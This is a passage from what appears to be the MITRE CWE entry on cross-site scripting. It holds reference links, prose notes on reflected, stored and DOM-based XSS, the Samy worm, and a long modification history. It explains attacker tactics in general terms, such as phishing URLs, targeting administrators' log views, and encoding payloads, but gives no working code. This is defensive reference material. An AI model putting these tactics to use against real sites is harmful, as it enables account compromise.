- [[REF-45|OWASP Enterprise Security API (ESAPI) Project]] — by OWASP — https://owasp.org/www-project-enterprise-security-api/ — (URL validated: 2025-07-24)
- [[REF-718|XSS Defense HOWTO]] — by Ivan Ristic — https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/xss-defense-howto/ — (URL validated: 2023-04-07)
- [[REF-719|Web Application Firewall]] — by OWASP — http://www.owasp.org/index.php/Web_Application_Firewall
- [[REF-720|Web Application Firewall Evaluation Criteria]] — by Web Application Security Consortium — http://projects.webappsec.org/w/page/13246985/Web%20Application%20Firewall%20Evaluation%20Criteria — (URL validated: 2023-04-07)
- [[REF-721|Firefox Implements httpOnly And is Vulnerable to XMLHTTPRequest]] — by RSnake
- [[REF-722|XMLHttpRequest allows reading HTTPOnly cookies]] — https://bugzilla.mozilla.org/show_bug.cgi?id=380418
- [[REF-723|Apache Wicket]] — http://wicket.apache.org/
- [[REF-724|XSS (Cross Site Scripting) Prevention Cheat Sheet]] — by OWASP — http://www.owasp.org/index.php/XSS_(Cross_Site_Scripting)_Prevention_Cheat_Sheet
- [[REF-725|DOM based XSS Prevention Cheat Sheet]] — by OWASP — http://www.owasp.org/index.php/DOM_based_XSS_Prevention_Cheat_Sheet
- [[REF-726|Top 25 series - Rank 1 - Cross Site Scripting]] — by Jason Lam — https://www.sans.org/blog/top-25-series-rank-1-cross-site-scripting/ — (URL validated: 2023-04-07)
- [[REF-62|The Art of Software Security Assessment]] — by Mark Dowd, John McDonald, Justin Schuh
- [[REF-956|Samy (computer worm)]] — by Wikipedia — https://en.wikipedia.org/wiki/Samy_(computer_worm) — (URL validated: 2018-01-16)
- [[REF-962|Automated Source Code Security Measure (ASCSM)]] — by Object Management Group (OMG) — http://www.omg.org/spec/ASCSM/1.0/
- [[REF-1481|D3FEND: Application Layer Firewall]] — by D3FEND — https://d3fend.mitre.org/dao/artifact/d3f:ApplicationLayerFirewall/ — (URL validated: 2025-09-06)
- [[REF-1482|D3FEND: D3-TL Trusted Library]] — by D3FEND — https://d3fend.mitre.org/technique/d3f:TrustedLibrary/ — (URL validated: 2025-09-06)

## Notes

- **Other:** The attack methods for XSS can vary depending on the type of XSS and the attacker's goal.

**Reflected XSS exploits (Type 1)** occur when an attacker causes a victim to supply dangerous content to a vulnerable web application, which is then reflected back to the victim and executed by the web browser. The most common mechanism for delivering malicious content is to include it as a parameter in a URL that is posted publicly or e-mailed directly to the victim. URLs constructed in this manner constitute the core of many phishing schemes, whereby an attacker convinces a victim to visit a URL that refers to a vulnerable site. After the site reflects the attacker's content back to the victim, the content is executed by the victim's browser.

In a **Stored XSS exploit (Type 2)**, the optimal place to inject malicious content is in an area that is displayed to either many users or particularly interesting users. Interesting users typically have elevated privileges in the application or interact with sensitive data that is valuable to the attacker. If one of these users executes malicious content, the attacker may be able to perform privileged operations on behalf of the user or gain access to sensitive data belonging to the user. For example, the attacker might inject XSS into a log message, which might not be handled properly when an administrator views the logs.

**DOM-based XSS (Type 0)** generally involves server-controlled, trusted script that is sent to the client, such as JavaScript that performs sanity checks on a form before the user submits it. If the server-supplied script processes user-supplied data and then injects it back into the web page (such as with dynamic HTML), then DOM-based XSS is possible.

- **Other:** Attackers frequently use a variety of methods to encode the malicious portion of the attack, such as URL encoding or Unicode, so the request looks less suspicious. Phishing attacks could be used to emulate trusted web sites and trick the victim into entering a password, allowing the attacker to compromise the victim's account on that web site.

- **Other:** Cross-site scripting (XSS) vulnerabilities occur when:

1. Untrusted data enters a web application, typically from a web request.
2. The web application dynamically generates a web page that contains this untrusted data.
3. During page generation, the application does not prevent the data from containing content that is executable by a web browser, such as JavaScript, HTML tags, HTML attributes, mouse events, Flash, ActiveX, etc.
4. A victim visits the generated web page through a web browser, which contains malicious script that was injected using the untrusted data.
5. Since the script comes from a web page that was sent by the web server, the victim's web browser executes the malicious script in the context of the web server's domain.
6. This effectively violates the intention of the web browser's same-origin policy, which states that scripts in one domain should not be able to access resources or run code in a different domain.

- **Relationship:** There can be a close relationship between XSS and CSRF (CWE-352).  An attacker might use CSRF in order to trick the victim into submitting requests to the server in which the requests contain an XSS payload.  A well-known example of this was the Samy worm on MySpace [REF-956]. The worm used XSS to insert malicious HTML sequences into a user's profile and add the attacker as a MySpace friend.  MySpace friends of that victim would then execute the payload to modify their own profiles, causing the worm to propagate exponentially. Since the victims did not intentionally insert the malicious script themselves, CSRF was a root cause.

- **Applicable Platform:** XSS flaws are very common in web applications, since they require a great deal of developer discipline to avoid them.

## Content History

### Submissions

- 2006-07-19 — PLOVER (Draft 3, 2006-07-19)

### Modifications

- 2008-07-01 — Eric Dalci — Cigital (1.0, 2008-09-09): updated Time_of_Introduction
- 2008-08-15 — Veracode (1.0, 2008-09-09): Suggested OWASP Top Ten 2004 mapping
- 2008-09-08 — CWE Content Team — MITRE: updated Alternate_Terms, Applicable_Platforms, Background_Details, Common_Consequences, Description, Relationships, Other_Notes, References, Taxonomy_Mappings, Weakness_Ordinalities
- 2009-01-12 — CWE Content Team — MITRE: updated Alternate_Terms, Applicable_Platforms, Background_Details, Common_Consequences, Demonstrative_Examples, Description, Detection_Factors, Enabling_Factors_for_Exploitation, Name, Observed_Examples, Other_Notes, Potential_Mitigations, References, Relationships
- 2009-03-10 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2009-05-27 — CWE Content Team — MITRE: updated Name
- 2009-07-27 — CWE Content Team — MITRE: updated Description
- 2009-10-29 — CWE Content Team — MITRE: updated Observed_Examples, Relationships
- 2009-12-28 — CWE Content Team — MITRE: updated Demonstrative_Examples, Description, Detection_Factors, Enabling_Factors_for_Exploitation, Observed_Examples
- 2010-02-16 — CWE Content Team — MITRE: updated Applicable_Platforms, Detection_Factors, Potential_Mitigations, References, Relationships, Taxonomy_Mappings
- 2010-04-05 — CWE Content Team — MITRE: updated Description, Potential_Mitigations, Related_Attack_Patterns
- 2010-06-21 — CWE Content Team — MITRE: updated Common_Consequences, Description, Name, Potential_Mitigations, References, Relationships
- 2010-09-27 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2011-03-29 — CWE Content Team — MITRE: updated Demonstrative_Examples, References
- 2011-06-01 — CWE Content Team — MITRE: updated Common_Consequences
- 2011-06-27 — CWE Content Team — MITRE: updated Relationships
- 2011-09-13 — CWE Content Team — MITRE: updated Detection_Factors, Potential_Mitigations
- 2012-05-11 — CWE Content Team — MITRE: updated References, Relationships
- 2012-10-30 — CWE Content Team — MITRE: updated Potential_Mitigations
- 2013-07-17 — CWE Content Team — MITRE: updated Relationships
- 2014-07-30 — CWE Content Team — MITRE: updated Relationships, Taxonomy_Mappings
- 2015-12-07 — CWE Content Team — MITRE: updated Relationships
- 2017-01-19 — CWE Content Team — MITRE: updated Related_Attack_Patterns
- 2017-05-03 — CWE Content Team — MITRE: updated Related_Attack_Patterns, Relationships
- 2017-11-08 — CWE Content Team — MITRE: updated Applicable_Platforms, Causal_Nature, Demonstrative_Examples, Enabling_Factors_for_Exploitation, Likelihood_of_Exploit, Modes_of_Introduction, References, Relationships
- 2018-03-27 — CWE Content Team — MITRE: updated Alternate_Terms, Demonstrative_Examples, Description, Observed_Examples, References, Relationship_Notes, Relationships
- 2019-01-03 — CWE Content Team — MITRE: updated References, Relationships, Taxonomy_Mappings
- 2019-09-19 — CWE Content Team — MITRE: updated Relationships
- 2020-02-24 — CWE Content Team — MITRE: updated Applicable_Platforms, Potential_Mitigations, Relationships
- 2020-06-25 — CWE Content Team — MITRE: updated Observed_Examples, Potential_Mitigations
- 2020-08-20 — CWE Content Team — MITRE: updated Relationships
- 2020-12-10 — CWE Content Team — MITRE: updated Relationships
- 2021-03-15 — CWE Content Team — MITRE: updated Demonstrative_Examples, Description
- 2021-07-20 — CWE Content Team — MITRE: updated Relationships
- 2021-10-28 — CWE Content Team — MITRE: updated Relationships
- 2022-06-28 — CWE Content Team — MITRE: updated Observed_Examples, Relationships
- 2022-10-13 — CWE Content Team — MITRE: updated Background_Details, Observed_Examples
- 2023-01-31 — CWE Content Team — MITRE: updated Alternate_Terms, Demonstrative_Examples, Description
- 2023-04-27 — CWE Content Team — MITRE: updated References, Relationships, Time_of_Introduction
- 2023-06-29 — CWE Content Team — MITRE: updated Mapping_Notes, Relationships
- 2024-02-29 — CWE Content Team — MITRE (4.14, 2024-02-29): updated Relationships
- 2024-11-19 — CWE Content Team — MITRE (4.16, 2024-11-19): updated Relationships
- 2025-04-03 — CWE Content Team — MITRE (4.17, 2025-04-03): updated Alternate_Terms, Common_Consequences, Description, Diagram, Other_Notes
- 2025-09-09 — CWE Content Team — MITRE (4.18, 2025-09-09): updated Applicable_Platforms, Observed_Examples, Potential_Mitigations, References
- 2025-12-11 — CWE Content Team — MITRE (4.19, 2025-12-11): updated Applicable_Platforms, Demonstrative_Examples, Relationships
